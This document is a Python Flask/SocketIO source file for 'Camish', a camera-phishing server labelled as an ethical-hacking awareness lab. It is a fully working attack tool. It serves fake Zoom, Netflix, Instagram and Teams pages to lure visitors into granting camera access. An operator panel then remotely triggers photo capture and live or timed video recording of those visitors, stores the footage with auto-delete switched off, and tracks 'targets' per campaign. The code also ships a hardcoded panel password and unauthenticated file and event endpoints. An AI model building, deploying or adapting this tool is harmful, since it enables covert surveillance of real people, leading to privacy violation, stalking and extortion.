"""
Camish — Campaign-Based Camera Phishing Awareness Lab
By Tech Sky - Ethical Hacking
"""
from flask import Flask, render_template, request, jsonify, send_from_directory, redirect, abort, session
from flask_socketio import SocketIO, emit, join_room
import os, base64, threading, time, uuid, secrets, json, re
from datetime import datetime

app = Flask(__name__)
app.config["SECRET_KEY"] = secrets.token_hex(24)
socketio = SocketIO(app, cors_allowed_origins="*", async_mode="threading")

UPLOAD_PHOTO        = os.path.join("uploads", "photos")
UPLOAD_VIDEO        = os.path.join("uploads", "videos")
CAMPAIGNS_FILE      = "campaigns.json"
AUTO_DELETE_SECONDS = None  # Auto-delete disabled — files are kept until manually cleared
ATTACKER_PASSWORD   = "techsky2025"
ATTACKER_URL_TOKEN  = secrets.token_urlsafe(32)

os.makedirs(UPLOAD_PHOTO, exist_ok=True)
os.makedirs(UPLOAD_VIDEO, exist_ok=True)

events    = []
targets   = {}
campaigns = {}

# ── Persistence ────────────────────────────────────────────────────────────────

def load_campaigns():
    global campaigns
    if os.path.exists(CAMPAIGNS_FILE):
        try:
            with open(CAMPAIGNS_FILE) as f:
                campaigns = json.load(f)
            print(f"  Loaded {len(campaigns)} campaign(s)")
        except Exception as e:
            print(f"  Could not load campaigns: {e}")

def save_campaigns():
    try:
        with open(CAMPAIGNS_FILE, "w") as f:
            json.dump(campaigns, f, indent=2)
    except Exception as e:
        print(f"  Save failed: {e}")

# ── Helpers ────────────────────────────────────────────────────────────────────

def log_event(kind, detail, slug=""):
    entry = {"time": datetime.now().strftime("%H:%M:%S"), "kind": kind, "detail": detail, "campaign": slug}
    events.append(entry)
    print(f"  [{entry['time']}] [{kind.upper().ljust(10)}] {detail}")
    socketio.emit("log_update", entry, room="attacker")

def auto_delete(filepath, delay=None):
    pass  # Auto-delete disabled — attacker manages files manually

def valid_slug(slug):
    return bool(re.match(r'^[a-zA-Z0-9_-]{3,60}$', slug))

def attacker_required():
    token = request.headers.get("X-Attacker-Token", "")
    if token != ATTACKER_URL_TOKEN:
        abort(403)

# ── Attacker panel ─────────────────────────────────────────────────────────────

@app.route("/panel/<token>", methods=["GET", "POST"])
def attacker(token):
    if token != ATTACKER_URL_TOKEN:
        abort(404)
    if request.method == "POST":
        if request.form.get("password", "") == ATTACKER_PASSWORD:
            session["attacker_auth"] = token
            return redirect(f"/panel/{token}")
        return render_template("attacker_login.html", error="Incorrect password", token=token)
    if session.get("attacker_auth") != token:
        return render_template("attacker_login.html", error=None, token=token)
    return render_template("attacker.html", token=token)

# ── Campaign target page — ONLY public route ──────────────────────────────────

@app.route("/<slug>")
def join_campaign(slug):
    c = campaigns.get(slug)
    if not c or c["status"] != "active":
        abort(404)
    c["hits"] += 1
    save_campaigns()
    socketio.emit("campaign_hit", {"slug": slug, "hits": c["hits"]}, room="attacker")
    return render_template("target.html", template=c["template"], slug=slug, campaign_name=c["name"], puburl=c.get("puburl",""))

# ── Campaign API ───────────────────────────────────────────────────────────────

@app.route("/api/campaigns", methods=["GET"])
def api_get_campaigns():
    attacker_required()
    return jsonify(list(campaigns.values()))

@app.route("/api/campaigns", methods=["POST"])
def api_create_campaign():
    attacker_required()
    data     = request.json or {}
    slug     = data.get("slug", "").strip().lower()
    name     = data.get("name", "").strip()
    template = data.get("template", "zoom")
    note     = data.get("note", "").strip()

    if not slug:
        return jsonify({"error": "Slug is required"}), 400
    if not valid_slug(slug):
        return jsonify({"error": "3-60 chars, letters/numbers/dash/underscore only"}), 400
    if slug in campaigns:
        return jsonify({"error": f"'{slug}' already exists"}), 409
    if template not in ("zoom", "netflix", "instagram", "teams"):
        return jsonify({"error": "Invalid template"}), 400

    puburl = data.get("puburl", "").strip().rstrip("/")
    c = {
        "slug": slug, "name": name or f"{template.title()} Campaign",
        "template": template, "status": "active", "note": note,
        "puburl": puburl,
        "created_at": datetime.now().strftime("%H:%M:%S %d/%m/%y"),
        "hits": 0, "captures": 0,
    }
    campaigns[slug] = c
    save_campaigns()
    log_event("campaign", f"Created: '{c['name']}' → /{slug} [{template}]")
    socketio.emit("campaign_created", c, room="attacker")
    return jsonify(c), 201

@app.route("/api/campaigns/<slug>", methods=["PATCH"])
def api_update_campaign(slug):
    attacker_required()
    c = campaigns.get(slug)
    if not c:
        return jsonify({"error": "Not found"}), 404
    data = request.json or {}
    if "status" in data and data["status"] in ("active", "paused", "stopped"):
        c["status"] = data["status"]
        log_event("campaign", f"'{c['name']}' → {data['status']}")
    if "name" in data and data["name"].strip():
        c["name"] = data["name"].strip()
    if "note" in data:
        c["note"] = data["note"].strip()
    if "puburl" in data:
        c["puburl"] = data["puburl"].strip().rstrip("/")
    save_campaigns()
    socketio.emit("campaign_updated", c, room="attacker")
    return jsonify(c)

@app.route("/api/campaigns/<slug>", methods=["DELETE"])
def api_delete_campaign(slug):
    attacker_required()
    c = campaigns.pop(slug, None)
    if not c:
        return jsonify({"error": "Not found"}), 404
    save_campaigns()
    log_event("campaign", f"Deleted: '{c['name']}'")
    socketio.emit("campaign_deleted", {"slug": slug}, room="attacker")
    return jsonify({"status": "deleted"})

# ── General API ────────────────────────────────────────────────────────────────

@app.route("/api/events")
def get_events():
    return jsonify(events[-200:])

@app.route("/api/delete/all", methods=["DELETE"])
def delete_all():
    count = 0
    for folder in [UPLOAD_PHOTO, UPLOAD_VIDEO]:
        for fn in os.listdir(folder):
            try:
                os.remove(os.path.join(folder, fn)); count += 1
            except Exception:
                pass
    events.clear()
    log_event("cleanup", f"All files purged ({count})")
    return jsonify({"deleted": count})

@app.route("/uploads/photos/<fname>")
def serve_photo(fname):
    dl = request.args.get("dl")
    return send_from_directory(UPLOAD_PHOTO, fname, as_attachment=bool(dl))

@app.route("/uploads/videos/<fname>")
def serve_video(fname):
    dl = request.args.get("dl")
    return send_from_directory(UPLOAD_VIDEO, fname, as_attachment=bool(dl))

# ── HTTP video upload — more reliable than socket for large blobs ─────────────

@app.route("/api/upload/video", methods=["POST"])
def upload_video():
    alias    = request.form.get("alias",    "unknown")
    slug     = request.form.get("slug",     "")
    template = request.form.get("template", "unknown")
    file     = request.files.get("video")
    if not file:
        return jsonify({"error": "no file"}), 400
    try:
        data  = file.read()
        ext   = "mp4" if file.mimetype and "mp4" in file.mimetype else "webm"
        fname = f"video_{alias}_{datetime.now().strftime('%H%M%S_%f')}.{ext}"
        fpath = os.path.join(UPLOAD_VIDEO, fname)
        with open(fpath, "wb") as fh:
            fh.write(data)
        auto_delete(fpath)
        log_event("video", f"Video (HTTP): {alias} [{template}] {len(data)//1024}KB", slug)
        if slug in campaigns:
            campaigns[slug]["captures"] += 1
            save_campaigns()
        socketio.emit("video_received", {
            "sid": "", "alias": alias, "fname": fname,
            "url": f"/uploads/videos/{fname}", "slug": slug,
            "time": datetime.now().strftime("%H:%M:%S"),
        }, room="attacker")
    except Exception as e:
        log_event("error", f"HTTP video upload failed: {e}")
        return jsonify({"error": str(e)}), 500
    return jsonify({"status": "ok", "fname": fname})


# ── Socket: Target ─────────────────────────────────────────────────────────────

@socketio.on("target_connect")
def on_target_connect(data):
    sid   = request.sid
    slug  = data.get("slug", "")
    c     = campaigns.get(slug, {})
    alias = data.get("alias", f"Target-{len(targets)+1:02d}")
    targets[sid] = {
        "sid": sid, "id": str(uuid.uuid4())[:8], "alias": alias,
        "template": data.get("template", "zoom"), "slug": slug,
        "campaign": c.get("name", slug), "status": "waiting",
        "connected_at": datetime.now().strftime("%H:%M:%S"),
        "captures": 0, "lastSnap": None,
    }
    join_room("targets")
    log_event("connect", f"{alias} joined '{c.get('name', slug)}'", slug)
    socketio.emit("target_joined", targets[sid], room="attacker")
    emit("registered", {"id": targets[sid]["id"], "alias": alias})

@socketio.on("target_camera_ready")
def on_camera_ready(data):
    sid = request.sid
    if sid in targets:
        targets[sid]["status"] = "active"
        log_event("camera", f"{targets[sid]['alias']} granted camera", targets[sid]["slug"])
        socketio.emit("target_status_update", {"sid": sid, "status": "active"}, room="attacker")

@socketio.on("photo_result")
def on_photo_result(data):
    sid   = request.sid
    t     = targets.get(sid, {})
    alias = t.get("alias", "unknown")
    slug  = t.get("slug", "")
    image_b64 = data.get("image", "")
    template  = data.get("template", "unknown")
    fname = ""
    try:
        raw       = image_b64.split(",", 1)[-1]
        img_bytes = base64.b64decode(raw)
        fname     = f"photo_{alias}_{datetime.now().strftime('%H%M%S_%f')}.jpg"
        fpath     = os.path.join(UPLOAD_PHOTO, fname)
        with open(fpath, "wb") as f:
            f.write(img_bytes)
        auto_delete(fpath)
        log_event("photo", f"Photo: {alias} [{template}] {len(img_bytes)//1024}KB", slug)
    except Exception as e:
        log_event("error", f"Photo save failed: {e}")

    if sid in targets:
        targets[sid]["captures"] += 1
        targets[sid]["status"]   = "captured"
    if slug in campaigns:
        campaigns[slug]["captures"] += 1
        save_campaigns()

    socketio.emit("photo_received", {
        "sid": sid, "alias": alias, "image": image_b64, "fname": fname,
        "url": f"/uploads/photos/{fname}",
        "template": template, "slug": slug, "campaign": t.get("campaign", ""),
        "time": datetime.now().strftime("%H:%M:%S"),
    }, room="attacker")
    socketio.emit("target_status_update", {
        "sid": sid, "status": "captured",
        "captures": targets.get(sid, {}).get("captures", 0),
    }, room="attacker")

@socketio.on("video_result")
def on_video_result(data):
    sid   = request.sid
    t     = targets.get(sid, {})
    alias = t.get("alias", "unknown")
    slug  = t.get("slug", "")
    video_b64 = data.get("video", "")
    fname = ""
    try:
        raw       = video_b64.split(",", 1)[-1]
        vid_bytes = base64.b64decode(raw)
        # Detect actual container from base64 header
        ext = 'mp4' if 'video/mp4' in video_b64[:50] else 'webm'
        fname = f"video_{alias}_{datetime.now().strftime('%H%M%S_%f')}.{ext}"
        fpath = os.path.join(UPLOAD_VIDEO, fname)
        with open(fpath, "wb") as f:
            f.write(vid_bytes)
        auto_delete(fpath)
        log_event("video", f"Video: {alias} {len(vid_bytes)//1024}KB", slug)
    except Exception as e:
        log_event("error", f"Video save failed: {e}")

    socketio.emit("video_received", {
        "sid": sid, "alias": alias, "fname": fname,
        "url": f"/uploads/videos/{fname}", "slug": slug,
        "campaign": targets.get(sid, {}).get("campaign", slug),
        "time": datetime.now().strftime("%H:%M:%S"),
    }, room="attacker")

# ── Socket: Attacker commands ──────────────────────────────────────────────────

@socketio.on("attacker_connect")
def on_attacker_connect():
    join_room("attacker")
    log_event("attacker", "Attacker panel connected")
    emit("init_state", {
        "targets": list(targets.values()),
        "campaigns": list(campaigns.values()),
        "events": events[-100:],
        "token": ATTACKER_URL_TOKEN,
    })

@socketio.on("cmd_capture_photo")
def cmd_capture_photo(data):
    sid = data.get("sid", "all")
    if sid == "all":
        socketio.emit("do_capture_photo", {}, room="targets")
        log_event("command", "Capture → ALL targets")
    else:
        socketio.emit("do_capture_photo", {}, to=sid)
        log_event("command", f"Capture → {targets.get(sid,{}).get('alias','?')}")

@socketio.on("cmd_capture_campaign")
def cmd_capture_campaign(data):
    slug = data.get("slug")
    sids = [s for s, t in targets.items() if t.get("slug") == slug]
    for s in sids:
        socketio.emit("do_capture_photo", {}, to=s)
    c = campaigns.get(slug, {})
    log_event("command", f"Capture → campaign '{c.get('name', slug)}' ({len(sids)} targets)")

@socketio.on("cmd_start_recording")
def cmd_start_recording(data):
    sid  = data.get("sid", "all")
    dur  = data.get("duration", 8)
    live = data.get("live", False)
    payload = {"duration": dur, "live": live}
    mode_str = "LIVE" if live else f"{dur}s"
    if sid == "all":
        socketio.emit("do_start_recording", payload, room="targets")
        log_event("command", f"Record {mode_str} → ALL")
    else:
        socketio.emit("do_start_recording", payload, to=sid)
        log_event("command", f"Record {mode_str} → {targets.get(sid,{}).get('alias','?')}")

@socketio.on("cmd_record_campaign")
def cmd_record_campaign(data):
    slug = data.get("slug")
    dur  = data.get("duration", 10)
    live = data.get("live", False)
    sids = [s for s, t in targets.items() if t.get("slug") == slug]
    payload  = {"duration": dur, "live": live}
    mode_str = "LIVE" if live else f"{dur}s"
    for s in sids:
        socketio.emit("do_start_recording", payload, to=s)
    c = campaigns.get(slug, {})
    log_event("command", f"Record {mode_str} → campaign '{c.get('name', slug)}' ({len(sids)} targets)")

@socketio.on("cmd_stop_campaign")
def cmd_stop_campaign(data):
    slug = data.get("slug")
    sids = [s for s, t in targets.items() if t.get("slug") == slug]
    for s in sids:
        socketio.emit("do_stop_recording", {}, to=s)
    c = campaigns.get(slug, {})
    log_event("command", f"Stop recording → campaign '{c.get('name', slug)}'")

@socketio.on("cmd_stop_recording")
def cmd_stop_recording(data):
    sid = data.get("sid", "all")
    if sid == "all":
        socketio.emit("do_stop_recording", {}, room="targets")
        log_event("command", "Stop recording → ALL")
    else:
        socketio.emit("do_stop_recording", {}, to=sid)
        log_event("command", f"Stop recording → {targets.get(sid,{}).get('alias','?')}")

@socketio.on("cmd_disconnect_target")
def cmd_disconnect_target(data):
    sid = data.get("sid")
    if sid:
        socketio.emit("do_disconnect", {}, to=sid)
        log_event("command", f"Disconnect → {targets.get(sid,{}).get('alias','?')}")

@socketio.on("disconnect")
def on_disconnect():
    sid = request.sid
    if sid in targets:
        t = targets.pop(sid)
        log_event("disconnect", f"{t['alias']} left", t.get("slug", ""))
        socketio.emit("target_left", {"sid": sid}, room="attacker")

# ── Boot ───────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    import socket as _s
    try:
        s = _s.socket(_s.AF_INET, _s.SOCK_DGRAM); s.connect(("8.8.8.8", 80))
        lan_ip = s.getsockname()[0]; s.close()
    except Exception:
        lan_ip = "127.0.0.1"

    load_campaigns()
    panel_url = f"http://{lan_ip}:5000/panel/{ATTACKER_URL_TOKEN}"

    print()
    print("═══════════════════════════════════════════════════════════════════")
    print("           CAMISH — Camera Phishing Simulation                  ")
    print("              By Tech Sky - Ethical Hacking                       ")
    print("═══════════════════════════════════════════════════════════════════")
    print("  🖥  ATTACKER PANEL (new URL every restart):                      ")
    print(f"  {panel_url}")
    print("═══════════════════════════════════════════════════════════════════")
    print(f"  🔑 Password : {ATTACKER_PASSWORD:<52} ")
    print("═══════════════════════════════════════════════════════════════════")
    print()

    socketio.run(app, host="0.0.0.0", port=5000, debug=False, allow_unsafe_werkzeug=True)
